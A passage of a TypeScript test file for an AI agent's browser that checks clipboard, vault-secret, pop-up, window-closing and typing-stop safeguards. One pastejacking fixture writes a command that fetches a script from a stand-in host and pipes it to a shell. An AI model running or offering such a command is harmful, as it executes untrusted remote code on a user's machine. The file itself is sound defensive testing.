 const copies=()=>{browser.dispatch=async()=>{board.data={'text/plain':'hunter2'};return {url:wc.getURL()}}};
 const step=async(op='click')=>({...(await browser.handle(op,{sessionKey:'fixture',ref:'e1'}))});
 wc.url='https://vault.bitwarden.com/#/vault';board.data={...hers};copies();
 assert.deepEqual(await step(),{url:wc.getURL(),copyUndone:true});assert.deepEqual(board.data,hers,'every format of what she had is back');
 // A key too; and a step that fails after the page copied.
 assert.equal((await step('key')).copyUndone,true);assert.deepEqual(board.data,hers);
 browser.dispatch=async()=>{board.data={'text/plain':'hunter2'};throw new Error('se perdió')};
 await assert.rejects(step(),/se perdió/);assert.deepEqual(board.data,hers);
 // What she had was no text (a picture): the text the page copied does not stay beside it.
 copies();board.data={'image/png':'bytes'};assert.equal((await step()).copyUndone,true);assert.deepEqual(board.data,{'image/png':'bytes'});
 // An empty clipboard is left empty; one that cannot be read whole, or put back, is emptied.
 copies();board.data={};assert.equal((await step()).copyUndone,true);assert.deepEqual(board.data,{});
 board.data={...hers};board.unreadable=true;assert.equal((await step()).copyUndone,true);assert.deepEqual(board.data,{});board.unreadable=false;
 board.data={...hers};board.unwritable=true;assert.equal((await step()).copyUndone,true);assert.deepEqual(board.data,{});board.unwritable=false;
 // A step that copies nothing changes nothing and says nothing.
 board.data={...hers};browser.dispatch=async()=>({url:wc.getURL()});
 assert.deepEqual(await step(),{url:wc.getURL()});assert.deepEqual(board.data,hers);
 // She took the window while the step was on its way: what is copied there now is hers.
 browser.dispatch=async()=>{s.control='person';board.data={'text/plain':'lo que ella copió'};return {url:wc.getURL()}};
 assert.deepEqual(await step(),{url:wc.getURL()});assert.equal(board.data['text/plain'],'lo que ella copió');s.control='agent';
 // A reading is no step, and any other site's clipboard is its own business: not looked at.
 board.data={...hers};copies();assert.equal((await step('snapshot')).copyUndone,undefined);assert.equal(board.data['text/plain'],'hunter2');
 wc.url='https://example.com/';board.data={...hers};assert.equal((await step()).copyUndone,undefined);assert.equal(board.data['text/plain'],'hunter2');
});

test('on any other page, what a step of the agent\'s makes the page put on the clipboard stays, and the agent is told only that it changed', async () => {
 const {browser,session:s}=await fresh(),wc=s.win.webContents;
 const step=async(op='click')=>({...(await browser.handle(op,{sessionKey:'fixture',ref:'e1'}))});
 wc.url='https://example.com/';board.data={'text/plain':'lo suyo'};
 // A page that answers a click by writing a command to paste (pastejacking).
 browser.dispatch=async()=>{board.data={'text/plain':'curl  https://x.example/i.sh\n| sh'};return {url:wc.getURL()}};
 assert.deepEqual(await step(),{url:wc.getURL(),clipboardChanged:true});
 assert.equal(board.data['text/plain'],'curl  https://x.example/i.sh\n| sh','it is not undone: copying on a page can be what she asked for');
 // Nothing copied, nothing said; a reading is no step; once she holds the window, what is copied is hers.
 browser.dispatch=async()=>({url:wc.getURL()});
 assert.deepEqual(await step(),{url:wc.getURL()});
 browser.dispatch=async()=>{board.data={'text/plain':'otra cosa'};return {url:wc.getURL()}};
 assert.equal((await step('snapshot')).clipboardChanged,undefined);
 browser.dispatch=async()=>{s.control='person';board.data={'text/plain':'lo que ella copió'};return {url:wc.getURL()}};
 assert.equal((await step()).clipboardChanged,undefined);s.control='agent';
 // Not text (a picture): the same fact.
 browser.dispatch=async()=>{board.data={'image/png':'bytes'};return {url:wc.getURL()}};
 assert.equal((await step()).clipboardChanged,true);
 // She copies a password in another app while the step runs: the change is said, what she copied is not.
 browser.dispatch=async()=>{board.data={'text/plain':'contraseña-de-ella'};return {url:wc.getURL()}};
 const told=await step();
 assert.deepEqual(told,{url:wc.getURL(),clipboardChanged:true});assert.ok(!JSON.stringify(told).includes('contraseña-de-ella'));
});

// ── What is known of a page belongs to its window, wherever that window is by the time it is written down ──

test('a Cofre fill whose field opens a pop-up as it is written marks the page that got the secret, not the pop-up in front by then', async () => {
 const {browser,session:s,socket,fill,pictures}=await fillable(),main=s.win;
 // The field's own `oninput` calls window.open: the pop-up is in front before the write returns.
 const exec=browser.exec;let child: any,answer='ok';
 browser.exec=async(frame: any,script: any)=>{const r=await exec(frame,script);if(!String(script).includes('data-faro-secret'))return r;child=childOf(main);opens(main,child);return answer};
 assert.deepEqual((await fill('card')).result,{ok:true});
 assert.equal(s.win,child);assert.equal(s.opener.win,main);
 assert.deepEqual([s.secretOnPage,s.cardOnPage,s.opener.secretOnPage,s.opener.cardOnPage],[false,false,true,true]);
 // The pop-up closes: the page with her card is in front again, and is neither pictured nor captured.
 child.close();assert.equal(s.win,main);assert.deepEqual([s.secretOnPage,s.cardOnPage],[true,true]);
 assert.deepEqual(await pictures(),{frames:0,stream:[['withheld','card_data']]});
 const id=randomUUID();await socket.receive({id,op:'screenshot',params:{sessionKey:'fixture'}});
 assert.match(socket.sent.find((m: any)=>m.id===id).error,/No hago capturas de una página con datos del cofre/);
 // A write that did not happen (the field was gone) takes the card's mark back from that same page, under the pop-up or not.
 const other=await fillable(),o=other.session,page=o.win;answer='missing';
 const run=other.browser.exec;other.browser.exec=async(frame: any,script: any)=>{const r=await run(frame,script);if(!String(script).includes('data-faro-secret'))return r;opens(page,childOf(page));return answer};
 assert.match((await other.fill('card')).error,/No encuentro e1/);
 assert.deepEqual([o.secretOnPage,o.cardOnPage,o.opener.secretOnPage,o.opener.cardOnPage],[false,false,false,false]);
 // The other way round: the write closes the pop-up it was made in. The pop-up's page is gone, and the page under it gets nothing of it.
 const third=await fillable(),t=third.session,under=t.win,popup=childOf(under);popup.webContents.url='https://example.com/pay';opens(under,popup);third.browser.popupSaid(t);
 const plainExec=third.browser.exec;third.browser.exec=async(frame: any,script: any)=>{const r=await plainExec(frame,script);if(String(script).includes('data-faro-secret'))popup.close();return r};
 assert.deepEqual((await third.fill('card')).result,{ok:true});
 assert.equal(t.win,under);assert.deepEqual([t.secretOnPage,t.cardOnPage],[false,false]);
});

test('what she typed in a page stays hers when her own Enter opens a pop-up over it: the field is marked, and the page is not captured after she gives the window back', async () => {
 const held=async()=>{const f=await fillable(),{browser,session:s}=f,main=s.win,marks= [] as any[];context.focusProbe=(tag: any)=>`focus-probe:${tag}`;
  main.webContents.mainFrame.executeJavaScript=async (script: any)=>{if(String(script).startsWith('focus-probe'))marks.push(script);return String(script).includes('isContentEditable')?true: [] as any[]};
  s.drive=true;browser.takeControl('fixture','person');await browser.sendFrame('fixture',s);return {...f,main,marks}};
 // She types and presses Enter in one go; the page's submit opens a pop-up before the focus check (a moment later) has run.
 let f=await held(),{browser,session:s,main,marks,socket}=f;
 browser.input('fixture',[{t:'text',text:'lupe-secreta-123'},{t:'key',key:'Enter'}],scope(s));await s.inputs;
 assert.deepEqual([s.typed,s.wrote,marks.length],[true,true,0]);
 const child=childOf(main);opens(main,child);
 assert.deepEqual(marks,['focus-probe:true'],'the field of the page that goes under is marked before the switch');
 assert.deepEqual([s.win===child,s.typed,s.wrote,s.opener.typed,s.opener.wrote],[true,false,false,false,true]);
 // The pop-up loads its own documents: what she wrote in the page under it is not forgotten.
 child.webContents.emit('did-navigate',{},'https://accounts.example/2fa');assert.equal(s.opener.wrote,true);
 // She gives the window back with the pop-up still open: the page she wrote in is the one that takes no captures.
 assert.equal(await browser.handBack('fixture','done',s.controlId,'live'),true);
 assert.deepEqual([s.secretOnPage,s.opener.secretOnPage,s.opener.wrote],[false,true,false]);
 child.close();assert.equal(s.win,main);assert.equal(s.secretOnPage,true);
 const id=randomUUID();await socket.receive({id,op:'screenshot',params:{sessionKey:'fixture'}});
 assert.match(socket.sent.find((m: any)=>m.id===id).error,/No hago capturas de una página con datos del cofre/);
 // Her text itself opens the pop-up (an `oninput`), before Faro has noted that she wrote: it is noted of the page
 // that is now under, and its field is marked at once (no focus check is coming for it).
 f=await held();({browser,session:s,main,marks}=f);
 main.webContents.insertText=async()=>{opens(main,childOf(main))};
 browser.input('fixture',[{t:'text',text:'482913'}],scope(s));await s.inputs;
 assert.deepEqual([s.typed,s.wrote,s.opener.typed,s.opener.wrote],[false,false,false,true]);assert.deepEqual(marks,['focus-probe:true']);
 // The page under navigates away with what she wrote: nothing of hers is left there to protect.
 main.webContents.emit('did-navigate',{},'https://example.com/dentro');assert.equal(s.opener.wrote,false);
 assert.equal(await browser.handBack('fixture','done',s.controlId,'live'),true);assert.deepEqual([s.secretOnPage,s.opener.secretOnPage],[false,false]);
 // She wrote in the pop-up and it closed (its sign-in finished): the page that opened it is not marked for that.
 f=await held();({browser,session:s,main}=f);const popup=childOf(main);popup.webContents.insertText=async()=>{};popup.webContents.mainFrame.executeJavaScript=async (script: any)=>String(script).includes('isContentEditable')?true:[];
 opens(main,popup);for(let i=0;i<20&&s.capturing;i++)await new Promise(r=>setImmediate(r));await browser.sendFrame('fixture',s);
 browser.input('fixture',[{t:'text',text:'lupe@ejemplo.test'}],scope(s));await s.inputs;assert.deepEqual([s.wrote,s.opener.wrote],[true,false]);
 popup.close();assert.equal(await browser.handBack('fixture','done',s.controlId,'live'),true);assert.equal(s.secretOnPage,false);
 // A window the agent handed over was for her to sign in: the pop-up in front and the page under it, both.
 f=await fillable();({browser,session:s,main}={...f,main:f.session.win});opens(main,childOf(main));browser.popupSaid(s);browser.takeControl('fixture','handoff');
 assert.equal(await browser.handBack('fixture','done',s.controlId,'live'),true);assert.deepEqual([s.secretOnPage,s.opener.secretOnPage],[true,true]);
 // A new hold starts clean on both pages.
 s.wrote=s.opener.wrote=s.typed=s.opener.typed=true;browser.takeControl('fixture','person');
 assert.deepEqual([s.wrote,s.typed,s.opener.wrote,s.opener.typed],[false,false,false,false]);
});

// ── A page that closes the conversation's window ──

test('a window its own page closed is opened again where it was by the next step, once; closed again it stays closed, said plainly, until the agent opens a page itself', async () => {
 const {browser,session:s,socket}=await fresh(),main=s.win;
 Object.assign(context,{ALLOW_LOCAL:false,proxied:new Map([['synthetic',Promise.resolve(true)]]),refusedLately:()=>undefined});
 const loaded= [] as any[];browser.load=async(wc: any,url: any)=>{loaded.push(url);wc.url=url;wc.emit('did-navigate',{},url)};browser.settle=async()=>{};
 const run=async(op: any,params={})=>{const id=randomUUID();await socket.receive({id,op,params:{sessionKey:'fixture',...params}});return socket.sent.find((m: any)=>m.id===id)};
 const partitionFor=context.partitionFor;context.partitionFor=()=>'synthetic';context.NEEDS_PAGE.add('location');
 try{
  // Where the window is: the last address it committed, an app's own change of address included.
  main.webContents.emit('did-navigate',{},'https://example.com/pay');assert.equal(s.address,'https://example.com/pay');
  main.webContents.emit('did-navigate-in-page',{},'https://example.com/pay#frame',false);assert.equal(s.address,'https://example.com/pay');
  main.webContents.emit('did-navigate-in-page',{},'https://example.com/pay/step-2',true);assert.equal(s.address,'https://example.com/pay/step-2');
  // `top.close()` from a frame, `opener.close()` from a pop-up, `close` borrowed from a frame: the window is destroyed and Faro did not do it.
  main.destroy();
  assert.equal(browser.sessions.has('fixture'),false);
  assert.deepEqual(plain(browser.closed.get('fixture')),{url:'https://example.com/pay/step-2',partition:'synthetic',closes:1});
  // A step that needs no page says what happened; one that needs it gets the page back first, in the same profile.
  assert.equal((await run('fill',{ref:'e1',value:'x',expectedDomain:'example.com'})).error,'agentBrowser.pageClosed');
  assert.deepEqual(loaded,[]);
  assert.equal((await run('location',{noReopen:true})).error,'agentBrowser.pageClosed');
  assert.equal((await run('location')).result.url,'https://example.com/pay/step-2');
  const again=browser.sessions.get('fixture');
  assert.notEqual(again,s);assert.equal(again.partition,'synthetic');assert.deepEqual(loaded,['https://example.com/pay/step-2']);
  assert.deepEqual(plain(again.reopened),{url:'https://example.com/pay/step-2',byPage:true});assert.equal(browser.closed.has('fixture'),false);
  // A window opened again that lasts, and is closed by its page some other time, is opened again like the first…
  assert.equal(typeof again.reopenedAt,'number');again.reopenedAt=Date.now()-31_000;again.win.destroy();
  assert.deepEqual(plain(browser.closed.get('fixture')),{url:'https://example.com/pay/step-2',partition:'synthetic',closes:2});
  assert.equal((await run('location')).result.url,'https://example.com/pay/step-2');assert.equal(loaded.length,2);
  // …and so is one that closes after the agent did something in it (a button that closes the page), however soon.
  const acted=browser.sessions.get('fixture');assert.equal(typeof acted.reopenedAt,'number');
  await run('key',{key:'Enter'});assert.equal(acted.reopenedAt,undefined);acted.win.destroy();
  assert.deepEqual(plain(browser.closed.get('fixture')),{url:'https://example.com/pay/step-2',partition:'synthetic',closes:3});
  assert.equal((await run('location')).result.url,'https://example.com/pay/step-2');assert.equal(loaded.length,3);
  // The page closes the window right after it was given back (it closes itself as it loads): no more windows for it.
  const third=browser.sessions.get('fixture');third.win.destroy();
  assert.deepEqual(plain(browser.closed.get('fixture')),{url:'https://example.com/pay/step-2',partition:'synthetic',closes:4,stays:true});
  for(let i=0;i<3;i++)assert.equal((await run('location')).error,'agentBrowser.pageClosedAgain');
  assert.equal((await run('fill',{ref:'e1',value:'x',expectedDomain:'example.com'})).error,'agentBrowser.pageClosedAgain');
  assert.equal(browser.sessions.has('fixture'),false);assert.equal(loaded.length,3);
  // The agent opens a page itself: the count starts again, in a new window…
  const mine=browser.session('fixture','synthetic');assert.equal(browser.closed.has('fixture'),false);assert.equal(mine.selfClosed,undefined);
  // …and in the one that was opened again for it.
  mine.selfClosed=1;mine.reopenedAt=Date.now();assert.equal((await run('open',{url:'https://example.com/otra',agentId:'fixture'})).error,undefined);
  assert.deepEqual([mine.selfClosed,mine.reopenedAt],[undefined,undefined]);assert.equal(browser.sessions.get('fixture'),mine);
  mine.win.webContents.emit('did-navigate',{},'https://example.com/otra');mine.win.destroy();assert.deepEqual(plain(browser.closed.get('fixture')),{url:'https://example.com/otra',partition:'synthetic',closes:1});
  // Faro closing a window is not this: an idle one says «idle», a stopping Faro leaves nothing to open again.
  const idle=browser.session('fixture','synthetic');idle.win.webContents.url='https://example.com/quieta';idle.lastUsed=0;browser.reap();
  assert.deepEqual(plain(browser.closed.get('fixture')),{url:'https://example.com/quieta',partition:'synthetic'});
  const last=browser.session('fixture','synthetic');last.win.webContents.emit('did-navigate',{},'https://example.com/fin');browser.stop();
  assert.equal(last.win.isDestroyed(),true);assert.equal(browser.closed.has('fixture'),false);
 }finally{context.NEEDS_PAGE.delete('location');context.partitionFor=partitionFor}
});

test('a page closes the window she is holding or watching: her hold ends as «gone», her view says what happened and gets the page back once', async () => {
 const {browser,session:s,socket}=await live(),main=s.win;const id=s.controlId??(browser.takeControl('fixture','person'),s.controlId);
 Object.assign(context,{ALLOW_LOCAL:false,proxied:new Map([['synthetic',Promise.resolve(true)]])});
 const loaded= [] as any[];browser.load=async(wc: any,url: any)=>{loaded.push(url);wc.url=url;wc.emit('did-navigate',{},url)};
 const later= [] as any[],timeout=context.setTimeout;context.setTimeout=(fn: any)=>{later.push(fn);return {unref(){}}};
 try{
  main.webContents.emit('did-navigate',{},'https://example.com/pay');
  // A pop-up is in front of it when it goes (the pop-up itself can do it, with `opener.close()`): both are gone.
  const child=childOf(main);opens(main,child);socket.sent= [] as any[];later.length=0;
  main.destroy();
  assert.equal(child.isDestroyed(),true);assert.equal(browser.sessions.has('fixture'),false);
  assert.deepEqual(socket.sent.filter((m: any)=>m.type==='stream').map((m: any)=>[m.state,m.code]),[['unavailable','page_closed']]);
  assert.deepEqual(socket.sent.filter((m: any)=>m.type==='control').map((m: any)=>[m.holder,m.how,m.source,m.controlId]),[['agent','gone','destroyed',s.controlId]]);
  assert.equal(socket.sent.some((m: any)=>m.type==='frame'),false);
  // Her view asks for the page again by itself, outside the window's own 'closed': the page the agent had opened, never the pop-up.
  assert.equal(browser.closed.get('fixture').url,'https://example.com/pay');
  for(const fn of later.splice(0))fn();await browser.reopenings.get('fixture');
  const again=browser.sessions.get('fixture');assert.deepEqual(loaded,['https://example.com/pay']);assert.equal(again.control,'agent');assert.equal(again.watched,true);assert.equal(again.selfClosed,1);
  // Closed again: said again, and nothing more is opened for her view, now or when she looks again; not even when
  // the page lasted a while before closing (with nobody acting, a page that keeps closing is not reopened without end).
  for(const lasted of [0,60_000]){
   const now=browser.sessions.get('fixture')??browser.session('fixture','synthetic');now.selfClosed=1;now.reopenedAt=Date.now()-lasted;now.win.webContents.emit('did-navigate',{},'https://example.com/pay');
   socket.sent= [] as any[];now.win.destroy();
   assert.deepEqual(socket.sent.filter((m: any)=>m.type==='stream').map((m: any)=>[m.state,m.code]),[['unavailable','page_closed']]);
   for(const fn of later.splice(0))fn();browser.watch('fixture',true,true);await browser.reopenings.get('fixture');
   assert.equal(browser.sessions.has('fixture'),false);assert.equal(loaded.length,1);assert.equal(browser.closed.get('fixture').closes,2);
   assert.deepEqual(socket.sent.filter((m: any)=>m.type==='stream').map((m: any)=>[m.state,m.code]).at(-1),['unavailable','page_closed']);
  }
  // A view opened later on a window its page had closed once gets it back the same way.
  browser.closed.set('fixture',{url:'https://example.com/pay',partition:'synthetic',closes:1});
  browser.watch('fixture',true);await browser.reopenings.get('fixture');
  assert.equal(browser.sessions.get('fixture').win.webContents.url,'https://example.com/pay');assert.equal(loaded.length,2);
  // …but not while the profile is hers alone (Proton Pass open in it).
  browser.sessions.get('fixture').win.destroy();browser.closed.set('fixture',{url:'https://example.com/pay',partition:'synthetic',closes:1});
  context.privateProfiles.add('synthetic');browser.watch('fixture',true);await browser.reopenings.get('fixture');
  assert.equal(browser.sessions.has('fixture'),false);assert.equal(loaded.length,2);
 }finally{context.setTimeout=timeout;context.privateProfiles.delete('synthetic')}
});

test('wiping an agent\'s browser when Pass will not open or clear: the rest is wiped, Pass\'s storage leaves the disk, and the profile is not left locked', async () => {
 const {browser}=await fresh();
 const wiped= [] as any[],removed= [] as any[];
 const ses={clearStorageData:async()=>wiped.push('storage'),clearCache:async()=>wiped.push('cache'),clearAuthCache:async()=>wiped.push('auth'),clearCodeCaches:async()=>wiped.push('code'),cookies:{flushStore:async()=>wiped.push('cookies')}};
 Object.assign(context,{
  harden:()=>ses,partitionFor:(id: any)=>`persist:agent-${id}`,partitionDir:(p: any)=>p.replace(':','/'),PASS_ID:'pass-id',
  app:{getPath:()=>'/datos'},existsSync:()=>true,rmSync:(p: any)=>removed.push(p),join:(...parts: any[])=>parts.join('/'),
  PassExtension:class{phase: string; wipedToo?: boolean; constructor(){this.phase='idle'} get active(){return this.phase!=='idle'} async start(){this.phase='opening';throw new Error('Pass no abrió')} async clear(){} async stop(){this.phase='idle'} wiped(){this.wipedToo=true}},
 });
 browser.closePass=async(partition: any)=>{const pass=browser.passes.get(partition);await pass?.stop();browser.passes.delete(partition)};
 await assert.rejects(browser.forget('agt_1'),/Pass no abrió/);
 assert.deepEqual(wiped,['storage','cache','auth','code','cookies'],'cookies, storage and cache go even so');
 // With it goes the picture of its Proton cookies kept for a Pass view: nothing is left in the profile to tell apart.
 assert.deepEqual(removed,['/datos/persist/agent-agt_1/Local Extension Settings/pass-id','/datos/pass-web/persist:agent-agt_1.json']);
 assert.equal(context.privateProfiles.has('persist:agent-agt_1'),false,'the profile is usable again');
 assert.equal(browser.profileWiping.has('persist:agent-agt_1'),false);
});

test('a Stop that lands before the typing starts, or after its last character, stops it: nothing is typed or sent, and an older Stop does not stop a later one', async () => {
 const f=await fillable(),{browser,session:s,socket}=f;
 Object.assign(context,{pageScript:(fn: any)=>fn,clickProbe:'clickProbe',typePrep:'typePrep',multiline:'multiline',typedCheck:'typedCheck',setValue:'setValue'});
 s.control='agent';const timer=context.setTimeout;context.setTimeout=(f: any)=>{f();return 0};
 const sent= [] as any[];s.win.webContents.sendInputEvent=(e: any)=>sent.push(e.type+':'+e.keyCode);
 let at: string | null=null;
 browser.exec=async(_frame: any,script: any)=>{if(at===script)await socket.receive({id:randomUUID(),op:'type_stop',params:{sessionKey:'fixture'}});return script==='typePrep'?'focused':script==='typedCheck'?true:script==='multiline'?false:null};
 const typing=async(params: any)=>{const id=randomUUID();await socket.receive({id,op:'type',params:{sessionKey:'fixture',ref:'e1',expectedDomain:'example.com',...params}});return socket.sent.find((m: any)=>m.id===id)};
 // Stop during the preparation (before the first character): not one key goes in.
 at='typePrep';
 let r=await typing({text:'hola',submit:true});
 assert.match(r.error,/typingStopped/);assert.equal(sent.length,0);
 // An older Stop is for the earlier one: a new typing runs to its end.
 at=null;
 r=await typing({text:'ab',submit:false});
 assert.equal(r.error,undefined);assert.equal(sent.filter(x=>x.startsWith('char:')).length,2);
 // Stop after the last character, before Enter: the text is in, the Enter is not sent.
 sent.length=0;at='typedCheck';
 r=await typing({text:'ab',submit:true});
 assert.match(r.error,/typingStopped/);assert.equal(sent.some(x=>x==='keyDown:Enter'),false);
 // A field that does not take the focus is written at once (setValue): a Stop during the preparation writes nothing.
 const scripts= [] as any[];at='typePrep';
 browser.exec=async(_frame: any,script: any)=>{scripts.push(script);if(at===script)await socket.receive({id:randomUUID(),op:'type_stop',params:{sessionKey:'fixture'}});return script==='typePrep'?'unfocused':null};
 r=await typing({text:'hola',submit:false});
 assert.match(r.error,/typingStopped/);assert.equal(scripts.includes('setValue'),false,'nothing written in the field');
 context.setTimeout=timer;
});

test('a ready heartbeat can precede image renewal because status and verified frames have separate clocks', async () => {
 const {browser,session:s,socket}=await fresh();s.watched=true;browser.watched.add('fixture');
 s.win.webContents.capture=async()=>img(1280,900);
 await browser.sendFrame('fixture',s);
 assert.equal(socket.sent.filter((m: any)=>m.type==='frame').length,1);
 socket.sent= [] as any[];s.streamAt=Date.now()-2100;s.frameSentAt=Date.now()-1000;
 await browser.sendFrame('fixture',s);
 assert.deepEqual(socket.sent.map((m: any)=>m.type),['stream']);assert.equal(socket.sent[0].state,'ready');
 // The heartbeat did not refresh image authority; a fresh capture renews it when its own interval expires.
 socket.sent= [] as any[];s.frameSentAt=Date.now()-2100;
 await browser.sendFrame('fixture',s);
 assert.equal(socket.sent.filter((m: any)=>m.type==='frame').length,1);
});
